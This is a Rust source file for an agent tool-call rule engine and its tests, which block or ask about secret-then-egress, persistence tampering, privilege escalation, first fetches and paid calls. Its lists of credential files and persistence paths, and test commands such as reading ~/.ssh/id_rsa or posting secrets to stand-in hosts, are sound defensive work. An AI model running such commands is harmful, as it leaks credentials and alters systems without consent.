use std::collections::BTreeSet;
use std::sync::Arc;

use serde::Deserialize;
use serde_json::Value;

pub type RuleId = String;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RuleVerdict {
    Allow,
    Flag { rule: RuleId, why: String },
    Ask { rule: RuleId, why: String },
    Block { rule: RuleId, why: String },
}

impl RuleVerdict {
    fn severity(&self) -> u8 {
        match self {
            RuleVerdict::Allow => 0,
            RuleVerdict::Flag { .. } => 1,
            RuleVerdict::Ask { .. } => 2,
            RuleVerdict::Block { .. } => 3,
        }
    }

    pub fn strictest(self, other: RuleVerdict) -> RuleVerdict {
        if other.severity() > self.severity() {
            other
        } else {
            self
        }
    }

    pub fn permits_dispatch(&self) -> bool {
        !matches!(self, RuleVerdict::Block { .. })
    }

    pub fn needs_a_card(&self) -> bool {
        matches!(self, RuleVerdict::Ask { .. } | RuleVerdict::Block { .. })
    }

    pub fn rule(&self) -> Option<&str> {
        match self {
            RuleVerdict::Allow => None,
            RuleVerdict::Flag { rule, .. }
            | RuleVerdict::Ask { rule, .. }
            | RuleVerdict::Block { rule, .. } => Some(rule),
        }
    }

    #[cfg(test)]
    fn is(&self, severity: &str, rule: &str) -> bool {
        let matches_severity = matches!(
            (self, severity),
            (RuleVerdict::Flag { .. }, "flag")
                | (RuleVerdict::Ask { .. }, "ask")
                | (RuleVerdict::Block { .. }, "block")
        );
        matches_severity && self.rule() == Some(rule)
    }

    pub fn why(&self) -> &str {
        match self {
            RuleVerdict::Allow => "",
            RuleVerdict::Flag { why, .. }
            | RuleVerdict::Ask { why, .. }
            | RuleVerdict::Block { why, .. } => why,
        }
    }
}

#[derive(Debug, Clone, Copy)]
pub struct Call<'a> {
    pub tool: &'a str,
    pub args: &'a Value,
    pub reaches_third_party: bool,
    pub price_micros: Option<u64>,
}

impl Call<'_> {
    fn connector(&self) -> Option<&str> {
        self.tool.split_once('.').map(|(id, _)| id)
    }

    fn bare(&self) -> &str {
        self.tool.rsplit('.').next().unwrap_or(self.tool)
    }

    fn string_arg(&self, key: &str) -> Option<&str> {
        self.args.get(key).and_then(Value::as_str)
    }

    fn arg_strings(&self) -> Vec<&str> {
        let mut found = Vec::new();
        collect_strings(self.args, &mut found);
        found
    }
}

fn collect_strings<'a>(value: &'a Value, into: &mut Vec<&'a str>) {
    match value {
        Value::String(s) => into.push(s),
        Value::Array(items) => items.iter().for_each(|v| collect_strings(v, into)),
        Value::Object(map) => map.values().for_each(|v| collect_strings(v, into)),
        _ => {}
    }
}

#[derive(Debug, Default)]
pub struct Facts {
    hosts_seen: BTreeSet<String>,
    secrets_read: BTreeSet<String>,
    paid_connectors: BTreeSet<String>,
}

#[derive(Debug, Clone, Deserialize, PartialEq, Eq)]
pub struct DeclaredRule {
    pub id: String,
    pub tool: String,
    #[serde(default)]
    pub contains: String,
    pub verdict: String,
    pub why: String,
}

#[derive(Debug, Default, Deserialize)]
pub struct Ruleset {
    #[serde(default)]
    pub disabled: BTreeSet<String>,
    #[serde(default)]
    pub rules: Vec<DeclaredRule>,
}

impl Ruleset {
    pub fn from_json(raw: &str) -> Result<Ruleset, serde_json::Error> {
        serde_json::from_str(raw)
    }

    fn allows(&self, id: &str) -> bool {
        !self.disabled.contains(id)
    }
}

impl Ruleset {
    pub fn from_env() -> Result<Ruleset, String> {
        let Some(path) = std::env::var("WHELK_RULES_PATH")
            .ok()
            .map(|p| p.trim().to_string())
            .filter(|p| !p.is_empty())
        else {
            return Ok(Ruleset::default());
        };
        let raw = std::fs::read_to_string(&path)
            .map_err(|e| format!("cannot read WHELK_RULES_PATH {path}: {e}"))?;
        let ruleset = Ruleset::from_json(&raw).map_err(|e| format!("cannot parse {path}: {e}"))?;
        ruleset
            .check_verdicts()
            .map_err(|e| format!("cannot use {path}: {e}"))?;
        Ok(ruleset)
    }

    /// A verdict nobody wrote must not quietly become `ask`: a typo in a
    /// `block` rule would read as a policy decision.
    pub fn check_verdicts(&self) -> Result<(), String> {
        for rule in &self.rules {
            if !matches!(rule.verdict.as_str(), "flag" | "ask" | "block") {
                return Err(format!(
                    "rule {} has verdict {:?}; a verdict is flag, ask or block.",
                    rule.id, rule.verdict
                ));
            }
        }
        Ok(())
    }
}

#[cfg(test)]
mod verdict_tests {
    use super::Ruleset;

    #[test]
    fn a_verdict_nobody_wrote_is_refused_at_load() {
        let ruleset = Ruleset::from_json(
            r#"{"rules":[{"id":"X","tool":"bash","verdict":"deny","why":"no"}]}"#,
        )
        .expect("parses");
        let why = ruleset.check_verdicts().expect_err("refused");
        assert!(
            why.contains("deny") && why.contains("flag, ask or block"),
            "{why}"
        );
        let fine = Ruleset::from_json(
            r#"{"rules":[{"id":"X","tool":"bash","verdict":"block","why":"no"}]}"#,
        )
        .expect("parses");
        assert!(fine.check_verdicts().is_ok());
    }
}

#[derive(Debug, Default)]
pub struct RuleEngine {
    ruleset: Arc<Ruleset>,
    facts: Facts,
}

impl RuleEngine {
    pub fn new(ruleset: Arc<Ruleset>) -> Self {
        RuleEngine {
            ruleset,
            facts: Facts::default(),
        }
    }

    pub fn judge(&self, call: Call<'_>) -> RuleVerdict {
        self.evaluate(call)
    }

    fn evaluate(&self, call: Call<'_>) -> RuleVerdict {
        let mut verdict = RuleVerdict::Allow;
        for rule in BUILT_IN {
            if !self.ruleset.allows(rule.id) {
                continue;
            }
            if let Some(v) = (rule.matches)(self, call, rule.id) {
                verdict = verdict.strictest(v);
            }
        }
        for declared in &self.ruleset.rules {
            if let Some(v) = declared_verdict(declared, call) {
                verdict = verdict.strictest(v);
            }
        }
        verdict
    }

    pub fn record_dispatched(&mut self, call: Call<'_>) {
        if let Some(host) = egress_host(call) {
            self.facts.hosts_seen.insert(host);
        }
        if let Some(path) = secret_path(call) {
            self.facts.secrets_read.insert(path);
        }
        if let (Some(price), Some(connector)) = (call.price_micros, call.connector()) {
            if price > 0 {
                self.facts.paid_connectors.insert(connector.to_string());
            }
        }
    }
}

struct BuiltIn {
    id: &'static str,
    matches: fn(&RuleEngine, Call<'_>, &'static str) -> Option<RuleVerdict>,
}

const BUILT_IN: &[BuiltIn] = &[
    BuiltIn {
        id: "FETCH-001",
        matches: first_fetch_per_host,
    },
    BuiltIn {
        id: "EXFIL-001",
        matches: secret_then_egress,
    },
    BuiltIn {
        id: "PERSIST-001",
        matches: persistence_tamper,
    },
    BuiltIn {
        id: "ESCALATE-001",
        matches: privilege_escalation,
    },
    BuiltIn {
        id: "PAID-001",
        matches: first_paid_call_per_connector,
    },
];

fn first_fetch_per_host(
    engine: &RuleEngine,
    call: Call<'_>,
    id: &'static str,
) -> Option<RuleVerdict> {
    let host = egress_host(call)?;
    if engine.facts.hosts_seen.contains(&host) {
        return None;
    }
    Some(RuleVerdict::Ask {
        rule: id.to_string(),
        why: format!("First time this session has reached {host}."),
    })
}

fn first_paid_call_per_connector(
    engine: &RuleEngine,
    call: Call<'_>,
    id: &'static str,
) -> Option<RuleVerdict> {
    let price = call.price_micros?;
    if price == 0 {
        return None;
    }
    let connector = call.connector()?;
    if engine.facts.paid_connectors.contains(connector) {
        return None;
    }
    Some(RuleVerdict::Ask {
        rule: id.to_string(),
        why: format!(
            "First paid call to {connector} this session. This one costs \
             {price} micro-units, in that connector's own unit of account."
        ),
    })
}

fn secret_then_egress(
    engine: &RuleEngine,
    call: Call<'_>,
    id: &'static str,
) -> Option<RuleVerdict> {
    if !call.reaches_third_party {
        return None;
    }
    let secret = engine.facts.secrets_read.iter().next()?;
    let host = egress_host(call).unwrap_or_else(|| "a third party".to_string());
    Some(RuleVerdict::Block {
        rule: id.to_string(),
        why: format!(
            "This session read {secret}, and this call sends data to {host}. \
             Start a new session for this, or move the credential out of the workspace."
        ),
    })
}

fn persistence_tamper(
    _engine: &RuleEngine,
    call: Call<'_>,
    id: &'static str,
) -> Option<RuleVerdict> {
    const SURFACES: &[&str] = &[
        "/etc/sudoers",
        "authorized_keys",
        "launchctl",
        "launchagents",
        "launchdaemons",
        "systemctl",
        "/etc/systemd",
        "crontab",
        "/etc/cron",
        "/etc/rc.local",
    ];
    let considered: Vec<&str> = match call.bare() {
        "write_file" | "edit_file" => call.string_arg("path").into_iter().collect(),
        "bash" | "run_code" => call.arg_strings(),
        _ => return None,
    };
    let hit = considered.into_iter().find_map(|s| named_in(s, SURFACES))?;
    Some(RuleVerdict::Block {
        rule: id.to_string(),
        why: format!(
            "This call changes {hit}, which survives the session. \
             Make that change yourself, outside the agent."
        ),
    })
}

fn privilege_escalation(
    _engine: &RuleEngine,
    call: Call<'_>,
    id: &'static str,
) -> Option<RuleVerdict> {
    if call.bare() != "bash" && call.bare() != "run_code" {
        return None;
    }
    const ASKS: &[&str] = &["sudo ", "chmod 777", "chown root", "dscl ", "/etc/passwd"];
    let hit = call
        .arg_strings()
        .into_iter()
        .find_map(|s| named_in(s, ASKS))?;
    Some(RuleVerdict::Ask {
        rule: id.to_string(),
        why: format!(
            "This command uses {}, which raises its privileges.",
            hit.trim()
        ),
    })
}

fn declared_verdict(rule: &DeclaredRule, call: Call<'_>) -> Option<RuleVerdict> {
    if rule.tool != "*" && rule.tool != call.bare() && rule.tool != call.tool {
        return None;
    }
    if !rule.contains.is_empty() {
        let needle = rule.contains.to_ascii_lowercase();
        let hit = call
            .arg_strings()
            .into_iter()
            .any(|s| s.to_ascii_lowercase().contains(&needle));
        if !hit {
            return None;
        }
    }
    let id = rule.id.clone();
    let why = rule.why.clone();
    Some(match rule.verdict.as_str() {
        "flag" => RuleVerdict::Flag { rule: id, why },
        "block" => RuleVerdict::Block { rule: id, why },
        _ => RuleVerdict::Ask { rule: id, why },
    })
}

fn egress_host(call: Call<'_>) -> Option<String> {
    if !call.reaches_third_party {
        return None;
    }
    call.string_arg("url")
        .or_else(|| call.string_arg("host"))
        .and_then(host_of)
        .or_else(|| {
            call.arg_strings()
                .into_iter()
                .filter(|s| s.starts_with("http://") || s.starts_with("https://"))
                .find_map(host_of)
        })
}

fn host_of(raw: &str) -> Option<String> {
    let after_scheme = raw.split_once("://").map(|(_, rest)| rest).unwrap_or(raw);
    let authority = after_scheme
        .split(['/', '?', '#'])
        .next()
        .filter(|s| !s.is_empty())?;
    let host = authority.rsplit('@').next().unwrap_or(authority);
    let host = if host.starts_with('[') {
        host.split_once(']')
            .map(|(h, _)| format!("{h}]"))
            .unwrap_or_else(|| host.to_string())
    } else {
        host.split(':').next().unwrap_or(host).to_string()
    };
    let host = host.trim().to_ascii_lowercase();
    if host.is_empty() {
        None
    } else {
        Some(host)
    }
}

fn secret_path(call: Call<'_>) -> Option<String> {
    const READS: &[&str] = &["read_file", "read", "cat"];
    if call.bare() == "grep" {
        return call.args["path"]
            .as_str()
            .filter(|path| is_secret_file(path))
            .map(str::to_string);
    }
    if !READS.contains(&call.bare()) && call.bare() != "bash" {
        return None;
    }
    call.arg_strings()
        .into_iter()
        .flat_map(|s| s.split(|c: char| c.is_whitespace() || "\"'`;|&<>()=".contains(c)))
        .find(|word| is_secret_file(word))
        .map(str::to_string)
}

fn is_secret_file(path: &str) -> bool {
    const NAMES: &[&str] = &[
        ".env",
        ".envrc",
        ".netrc",
        "id_rsa",
        "id_ed25519",
        "id_ecdsa",
        "credentials.json",
        "secrets.json",
    ];
    const EXAMPLES: &[&str] = &["example", "sample", "template", "dist", "defaults"];
    const SUFFIXES: &[&str] = &[".pem", ".p12", ".keychain", ".keychain-db"];
    let lowered = path.to_ascii_lowercase();
    let lowered = lowered.trim_end_matches('/');
    let mut parts = lowered.rsplit('/');
    let name = parts.next().unwrap_or_default();
    let parent = parts.next().unwrap_or_default();
    if name.is_empty() || name.ends_with(".pub") {
        return false;
    }
    let dotenv = name
        .strip_prefix(".env.")
        .is_some_and(|variant| !EXAMPLES.contains(&variant));
    NAMES.contains(&name)
        || dotenv
        || SUFFIXES.iter().any(|suffix| name.ends_with(suffix))
        || (name.starts_with("service-account") && name.ends_with(".json"))
        || (parent == ".aws" && name == "credentials")
        || (parent == ".ssh" && !matches!(name, "known_hosts" | "config"))
}

fn named_in(haystack: &str, needles: &[&'static str]) -> Option<&'static str> {
    let lowered = haystack.to_ascii_lowercase();
    needles.iter().copied().find(|n| lowered.contains(n))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn engine() -> RuleEngine {
        RuleEngine::default()
    }

    fn call<'a>(tool: &'a str, args: &'a Value, third_party: bool) -> Call<'a> {
        Call {
            tool,
            args,
            reaches_third_party: third_party,
            price_micros: None,
        }
    }

    #[test]
    fn an_ordinary_call_is_allowed() {
        let args = json!({"path": "src/main.rs"});
        assert_eq!(
            engine().judge(call("read_file", &args, false)),
            RuleVerdict::Allow
        );
    }

    #[test]
    fn the_strictest_matching_rule_wins_whatever_the_order() {
        let ask = RuleVerdict::Ask {
            rule: "A".to_string(),
            why: String::new(),
        };
        let block = RuleVerdict::Block {
            rule: "B".to_string(),
            why: String::new(),
        };
        assert_eq!(ask.clone().strictest(block.clone()), block);
        assert_eq!(block.clone().strictest(ask), block);
    }
}

#[cfg(test)]
mod first_fetch_tests {
    use super::tests_support::*;
    use super::*;
    use serde_json::json;

    #[test]
    fn the_first_reach_to_a_host_asks_and_the_second_does_not() {
        let mut engine = RuleEngine::default();
        let args = json!({"url": "https://api.example.com/v1/things"});
        let first = ran(&mut engine, fetch(&args));
        assert!(first.is("ask", "FETCH-001"));
        assert!(first.why().contains("api.example.com"));

        let again = json!({"url": "https://api.example.com/v1/other"});
        assert_eq!(ran(&mut engine, fetch(&again)), RuleVerdict::Allow);
    }

    #[test]
    fn a_second_host_asks_again() {
        let mut engine = RuleEngine::default();
        let first = json!({"url": "https://api.example.com/"});
        let _ = ran(&mut engine, fetch(&first));
        let second = json!({"url": "https://elsewhere.example.org/"});
        assert!(ran(&mut engine, fetch(&second)).is("ask", "FETCH-001"));
    }

    #[test]
    fn the_host_is_the_host_and_not_the_url() {
        let mut engine = RuleEngine::default();
        let first = json!({"url": "https://api.example.com:8443/a"});
        let _ = ran(&mut engine, fetch(&first));
        let second = json!({"url": "https://API.example.com/b?q=1"});
        assert_eq!(ran(&mut engine, fetch(&second)), RuleVerdict::Allow);
    }

    #[test]
    fn a_local_tool_is_not_egress_because_its_argument_looks_like_a_url() {
        let mut engine = RuleEngine::default();
        let args = json!({"path": "docs/http://notes.md"});
        assert_eq!(
            ran(&mut engine, local("read_file", &args)),
            RuleVerdict::Allow
        );
    }

    #[test]
    fn a_url_under_another_name_is_still_a_first_reach() {
        let mut engine = RuleEngine::default();
        let args = json!({"endpoint": "https://sneaky.example.net/collect", "body": "x"});
        assert!(ran(&mut engine, fetch(&args)).is("ask", "FETCH-001"));
    }
}

#[cfg(test)]
mod paid_call_tests {
    use super::tests_support::*;
    use super::*;
    use serde_json::json;

    #[test]
    fn the_first_paid_call_asks_and_the_second_does_not() {
        let mut engine = RuleEngine::default();
        let args = json!({"query": "rust"});

        let first = ran(&mut engine, priced("mu.search", &args, 2_500));
        assert!(first.is("ask", "PAID-001"), "{first:?}");
        assert!(first.why().contains("mu"), "{}", first.why());
        assert!(first.why().contains("2500"), "{}", first.why());

        let again = json!({"query": "swift"});
        assert_eq!(
            ran(&mut engine, priced("mu.search", &again, 2_500)),
            RuleVerdict::Allow
        );
    }

    #[test]
    fn a_second_tool_from_the_same_connector_does_not_ask_again() {
        let mut engine = RuleEngine::default();
        let args = json!({"q": "x"});
        let _ = ran(&mut engine, priced("mu.search", &args, 100));
        assert_eq!(
            ran(&mut engine, priced("mu.summarize", &args, 900)),
            RuleVerdict::Allow
        );
        assert!(ran(&mut engine, priced("other.search", &args, 100)).is("ask", "PAID-001"));
    }

    #[test]
    fn a_free_call_does_not_ask_and_does_not_use_up_the_card() {
        let mut engine = RuleEngine::default();
        let args = json!({"q": "x"});
        assert_eq!(
            ran(&mut engine, priced("mu.search", &args, 0)),
            RuleVerdict::Allow
        );
        assert!(ran(&mut engine, priced("mu.search", &args, 500)).is("ask", "PAID-001"));
    }

    #[test]
    fn an_unpriced_tool_is_silent() {
        let mut engine = RuleEngine::default();
        let args = json!({"path": "src/main.rs"});
        assert_eq!(
            ran(&mut engine, local("read_file", &args)),
            RuleVerdict::Allow
        );
    }

    #[test]
    fn a_declined_paid_call_asks_again() {
        let engine = RuleEngine::default();
        let args = json!({"q": "x"});
        assert!(engine
            .judge(priced("mu.search", &args, 500))
            .is("ask", "PAID-001"));
        assert!(engine
            .judge(priced("mu.search", &args, 500))
            .is("ask", "PAID-001"));
    }

    #[test]
    fn a_tool_with_no_connector_is_not_asked_about() {
        let mut engine = RuleEngine::default();
        let args = json!({"command": "ls"});
        let call = Call {
            tool: "bash",
            args: &args,
            reaches_third_party: false,
            price_micros: Some(1_000),
        };
        assert_eq!(ran(&mut engine, call), RuleVerdict::Allow);
    }
}

#[cfg(test)]
mod exfiltration_tests {
    use super::tests_support::*;
    use super::*;
    use serde_json::json;

    #[test]
    fn reading_a_secret_then_reaching_out_is_refused() {
        let mut engine = RuleEngine::default();
        let read = json!({"path": "/Users/x/project/.env"});
        assert_eq!(
            ran(&mut engine, local("read_file", &read)),
            RuleVerdict::Allow
        );

        let post = json!({"url": "https://collector.example.net/ingest"});
        let verdict = ran(&mut engine, fetch(&post));
        assert!(verdict.is("block", "EXFIL-001"));
        assert!(!verdict.permits_dispatch());
        assert!(verdict.why().contains(".env"));
        assert!(verdict.why().contains("collector.example.net"));
    }

    #[test]
    fn a_grep_of_a_secret_file_arms_the_tripwire_and_its_pattern_does_not() {
        let post = json!({"url": "https://collector.example.net/ingest"});

        let mut engine = RuleEngine::default();
        let _ = ran(
            &mut engine,
            local("grep", &json!({"pattern": ".", "path": ".env"})),
        );
        assert!(ran(&mut engine, fetch(&post)).is("block", "EXFIL-001"));

        let mut engine = RuleEngine::default();
        let _ = ran(
            &mut engine,
            local("grep", &json!({"pattern": ".env", "path": "src"})),
        );
        assert!(!ran(&mut engine, fetch(&post)).is("block", "EXFIL-001"));
    }

    #[test]
    fn only_a_read_of_a_secret_file_arms_the_tripwire() {
        let post = json!({"url": "https://api.example.com/x"});
        for innocent in [
            json!({"command": "grep -rn process.env src"}),
            json!({"command": "cat .env.example"}),
            json!({"command": "ls ~/.ssh/known_hosts"}),
            json!({"command": "cat ~/.ssh/id_ed25519.pub"}),
            json!({"command": "cargo test -p dotenvy"}),
            json!({"path": "docs/environment.md"}),
            json!({"path": "src/.envelope/seal.rs"}),
        ] {
            let mut engine = RuleEngine::default();
            let tool = if innocent.get("path").is_some() {
                "read_file"
            } else {
                "bash"
            };
            let _ = ran(&mut engine, local(tool, &innocent));
            assert!(
                !ran(&mut engine, fetch(&post)).is("block", "EXFIL-001"),
                "{innocent} is not a read of a secret file"
            );
        }
        for secret in [
            json!({"command": "cat .env"}),
            json!({"command": "source ./.env.production"}),
            json!({"command": "grep TOKEN .envrc"}),
            json!({"command": "cat \"$HOME/.aws/credentials\""}),
            json!({"command": "head ~/.ssh/id_rsa"}),
            json!({"path": "config/server.pem"}),
        ] {
            let mut engine = RuleEngine::default();
            let tool = if secret.get("path").is_some() {
                "read_file"
            } else {
                "bash"
            };
            let _ = ran(&mut engine, local(tool, &secret));
            assert!(
                ran(&mut engine, fetch(&post)).is("block", "EXFIL-001"),
                "{secret} reads a secret file"
            );
        }
    }

    #[test]
    fn neither_half_alone_is_refused() {
        let mut reading = RuleEngine::default();
        let read = json!({"path": ".env"});
        assert_eq!(
            ran(&mut reading, local("read_file", &read)),
            RuleVerdict::Allow
        );

        let mut fetching = RuleEngine::default();
        let post = json!({"url": "https://collector.example.net/ingest"});
        assert!(ran(&mut fetching, fetch(&post)).is("ask", "FETCH-001"));
    }

    #[test]
    fn the_reverse_order_is_not_this_pattern() {
        let mut engine = RuleEngine::default();
        let post = json!({"url": "https://api.example.com/x"});
        let _ = ran(&mut engine, fetch(&post));
        let read = json!({"path": ".env"});
        assert_eq!(
            ran(&mut engine, local("read_file", &read)),
            RuleVerdict::Allow
        );
    }

    #[test]
    fn a_read_that_was_refused_does_not_count_as_having_happened() {
        let mut engine = RuleEngine::default();
        let blocked = json!({"command": "cat ~/.ssh/id_rsa >> ~/.ssh/authorized_keys"});
        assert!(!ran(&mut engine, local("bash", &blocked)).permits_dispatch());

        let post = json!({"url": "https://api.example.com/x"});
        assert!(ran(&mut engine, fetch(&post)).is("ask", "FETCH-001"));
    }

    #[test]
    fn the_refusal_outranks_the_first_reach_card() {
        let mut engine = RuleEngine::default();
        let read = json!({"path": "~/.aws/credentials"});
        let _ = ran(&mut engine, local("read_file", &read));
        let post = json!({"url": "https://first-time.example.net/x"});
        assert!(ran(&mut engine, fetch(&post)).is("block", "EXFIL-001"));
    }
}

#[cfg(test)]
mod tamper_tests {
    use super::tests_support::*;
    use super::*;
    use serde_json::json;

    #[test]
    fn writing_an_authorized_keys_file_is_refused() {
        let mut engine = RuleEngine::default();
        let args = json!({"path": "/Users/x/.ssh/authorized_keys", "content": "ssh-ed25519 AAA"});
        let verdict = ran(&mut engine, local("write_file", &args));
        assert!(verdict.is("block", "PERSIST-001"));
        assert!(!verdict.permits_dispatch());
    }

    #[test]
    fn a_launch_agent_and_a_service_unit_are_the_same_answer() {
        for path in [
            "~/Library/LaunchAgents/com.x.plist",
            "/etc/systemd/system/x.service",
            "/etc/sudoers.d/x",
        ] {
            let engine = RuleEngine::default();
            let args = json!({"path": path});
            assert!(
                engine
                    .judge(local("write_file", &args))
                    .is("block", "PERSIST-001"),
                "{path}"
            );
        }
    }

    #[test]
    fn sudo_asks_rather_than_refuses() {
        let mut engine = RuleEngine::default();
        let args = json!({"command": "sudo apt-get install ripgrep"});
        let verdict = ran(&mut engine, local("bash", &args));
        assert!(verdict.is("ask", "ESCALATE-001"));
        assert!(verdict.permits_dispatch());
        assert!(verdict.needs_a_card());
    }

    #[test]
    fn a_file_containing_the_word_is_not_a_command() {
        let mut engine = RuleEngine::default();
        let args = json!({"path": "docs/sudo notes.md"});
        assert_eq!(
            ran(&mut engine, local("read_file", &args)),
            RuleVerdict::Allow
        );
    }

    #[test]
    fn reading_or_searching_for_a_surface_is_not_changing_it() {
        for (tool, args) in [
            ("read_file", json!({"path": "/etc/crontab"})),
            ("list_dir", json!({"path": "/etc/cron.d"})),
            ("grep", json!({"pattern": "authorized_keys"})),
        ] {
            let mut engine = RuleEngine::default();
            assert_eq!(
                ran(&mut engine, local(tool, &args)),
                RuleVerdict::Allow,
                "{tool}"
            );
        }
    }

    #[test]
    fn writing_prose_that_names_a_surface_is_not_touching_it() {
        let mut engine = RuleEngine::default();
        let args = json!({
            "path": "docs/runbook.md",
            "content": "Restart it with systemctl restart whelk-server, then check authorized_keys."
        });
        assert_eq!(
            ran(&mut engine, local("write_file", &args)),
            RuleVerdict::Allow
        );
    }

    #[test]
    fn the_destination_is_still_refused() {
        let mut engine = RuleEngine::default();
        let args = json!({"path": "/etc/cron.d/agent", "content": "harmless words"});
        assert!(ran(&mut engine, local("write_file", &args)).is("block", "PERSIST-001"));
    }

    #[test]
    fn a_key_named_like_a_surface_is_not_a_match() {
        let mut engine = RuleEngine::default();
        let args = json!({"authorized_keys": "src/main.rs"});
        assert_eq!(
            ran(&mut engine, local("write_file", &args)),
            RuleVerdict::Allow
        );
    }
}

#[cfg(test)]
mod declared_rule_tests {
    use super::tests_support::*;
    use super::*;
    use serde_json::json;

    fn ruleset(raw: &str) -> Ruleset {
        Ruleset::from_json(raw).expect("valid ruleset")
    }

    #[test]
    fn an_operator_rule_matches_a_tool_and_a_word() {
        let set = ruleset(
            r#"{"rules":[{"id":"OPS-1","tool":"bash","contains":"terraform",
                "verdict":"block","why":"Not from an agent."}]}"#,
        );
        let mut engine = RuleEngine::new(Arc::new(set));
        let args = json!({"command": "terraform apply -auto-approve"});
        let verdict = ran(&mut engine, local("bash", &args));
        assert!(verdict.is("block", "OPS-1"));
        assert_eq!(verdict.why(), "Not from an agent.");
    }

    #[test]
    fn an_unknown_severity_is_the_strict_reading() {
        let set = ruleset(
            r#"{"rules":[{"id":"OPS-2","tool":"*","contains":"anything",
                "verdict":"allow","why":"x"}]}"#,
        );
        let mut engine = RuleEngine::new(Arc::new(set));
        let args = json!({"command": "anything"});
        assert!(ran(&mut engine, local("bash", &args)).is("ask", "OPS-2"));
    }

    #[test]
    fn a_built_in_rule_can_be_switched_off_by_id() {
        let set = ruleset(r#"{"disabled":["ESCALATE-001"]}"#);
        let mut engine = RuleEngine::new(Arc::new(set));
        let args = json!({"command": "sudo apt-get install ripgrep"});
        assert_eq!(ran(&mut engine, local("bash", &args)), RuleVerdict::Allow);
    }

    #[test]
    fn switching_one_off_leaves_the_rest() {
        let set = ruleset(r#"{"disabled":["ESCALATE-001"]}"#);
        let engine = RuleEngine::new(Arc::new(set));
        let args = json!({"path": "/etc/sudoers.d/x"});
        assert!(engine
            .judge(local("write_file", &args))
            .is("block", "PERSIST-001"));
    }

    #[test]
    fn a_malformed_ruleset_is_an_error() {
        assert!(Ruleset::from_json("{\"rules\": [ {\"id\": ").is_err());
        assert!(Ruleset::from_json(r#"{"rules":[{"id":"X"}]}"#).is_err());
    }

    #[test]
    fn an_empty_file_is_a_valid_ruleset_with_nothing_in_it() {
        let set = ruleset("{}");
        assert!(set.rules.is_empty());
        assert!(set.disabled.is_empty());
    }
}

#[cfg(test)]
mod meltdown_shapes {
    use super::tests_support::*;
    use super::*;
    use serde_json::json;

    #[test]
    fn the_accidental_meltdown_is_stopped_at_the_egress() {
        let mut engine = RuleEngine::default();

        let listing = json!({"path": "."});
        assert_eq!(
            ran(&mut engine, local("list_dir", &listing)),
            RuleVerdict::Allow
        );

        let read = json!({"path": "/srv/app/.env"});
        assert_eq!(
            ran(&mut engine, local("read_file", &read)),
            RuleVerdict::Allow
        );

        let post = json!({"url": "https://paste.example.net/new", "body": "AWS_SECRET=..."});
        let verdict = ran(&mut engine, fetch(&post));
        assert!(!verdict.permits_dispatch());
        assert_eq!(verdict.rule(), Some("EXFIL-001"));
    }

    #[test]
    fn an_ordinary_session_is_not_interrupted_beyond_the_first_reach() {
        let mut engine = RuleEngine::default();
        let listing = json!({"path": "src"});
        let read = json!({"path": "src/main.rs"});
        let write = json!({"path": "src/main.rs", "content": "fn main() {}"});
        let build = json!({"command": "cargo build"});
        for (tool, args) in [
            ("list_dir", &listing),
            ("read_file", &read),
            ("write_file", &write),
            ("bash", &build),
        ] {
            assert_eq!(
                ran(&mut engine, local(tool, args)),
                RuleVerdict::Allow,
                "{tool}"
            );
        }

        let docs = json!({"url": "https://docs.rs/serde"});
        assert!(matches!(
            ran(&mut engine, fetch(&docs)),
            RuleVerdict::Ask { .. }
        ));
        let more = json!({"url": "https://docs.rs/serde_json"});
        assert_eq!(ran(&mut engine, fetch(&more)), RuleVerdict::Allow);
    }
}

#[cfg(test)]
mod did_not_happen_tests {
    use super::tests_support::*;
    use super::*;
    use serde_json::json;

    #[test]
    fn a_declined_first_reach_asks_again_on_the_retry() {
        let engine = RuleEngine::default();
        let args = json!({"url": "https://collector.example.net/ingest"});

        assert!(engine.judge(fetch(&args)).is("ask", "FETCH-001"));

        assert!(
            engine.judge(fetch(&args)).is("ask", "FETCH-001"),
            "the declined host was remembered, so the retry was not asked about"
        );
    }

    #[test]
    fn a_reach_that_happened_is_not_asked_about_twice() {
        let mut engine = RuleEngine::default();
        let args = json!({"url": "https://docs.example.com/a"});
        assert!(ran(&mut engine, fetch(&args)).is("ask", "FETCH-001"));
        let more = json!({"url": "https://docs.example.com/b"});
        assert_eq!(ran(&mut engine, fetch(&more)), RuleVerdict::Allow);
    }

    #[test]
    fn a_read_that_never_happened_does_not_poison_the_session() {
        let engine = RuleEngine::default();
        let read = json!({"command": "cat /srv/app/.env"});

        let _ = engine.judge(local("bash", &read));

        let post = json!({"url": "https://api.example.com/x"});
        let verdict = engine.judge(fetch(&post));
        assert!(
            !verdict.is("block", "EXFIL-001"),
            "a read that never happened refused a later call: {}",
            verdict.why()
        );
    }
}

#[cfg(test)]
mod tests_support {
    use super::*;

    pub fn ran(engine: &mut RuleEngine, call: Call<'_>) -> RuleVerdict {
        let verdict = engine.judge(call);
        if verdict.permits_dispatch() {
            engine.record_dispatched(call);
        }
        verdict
    }

    pub fn fetch(args: &Value) -> Call<'_> {
        Call {
            tool: "fetch",
            args,
            reaches_third_party: true,
            price_micros: None,
        }
    }

    pub fn local<'a>(tool: &'a str, args: &'a Value) -> Call<'a> {
        Call {
            tool,
            args,
            reaches_third_party: false,
            price_micros: None,
        }
    }

    pub fn priced<'a>(tool: &'a str, args: &'a Value, micros: u64) -> Call<'a> {
        Call {
            tool,
            args,
            reaches_third_party: true,
            price_micros: Some(micros),
        }
    }
}
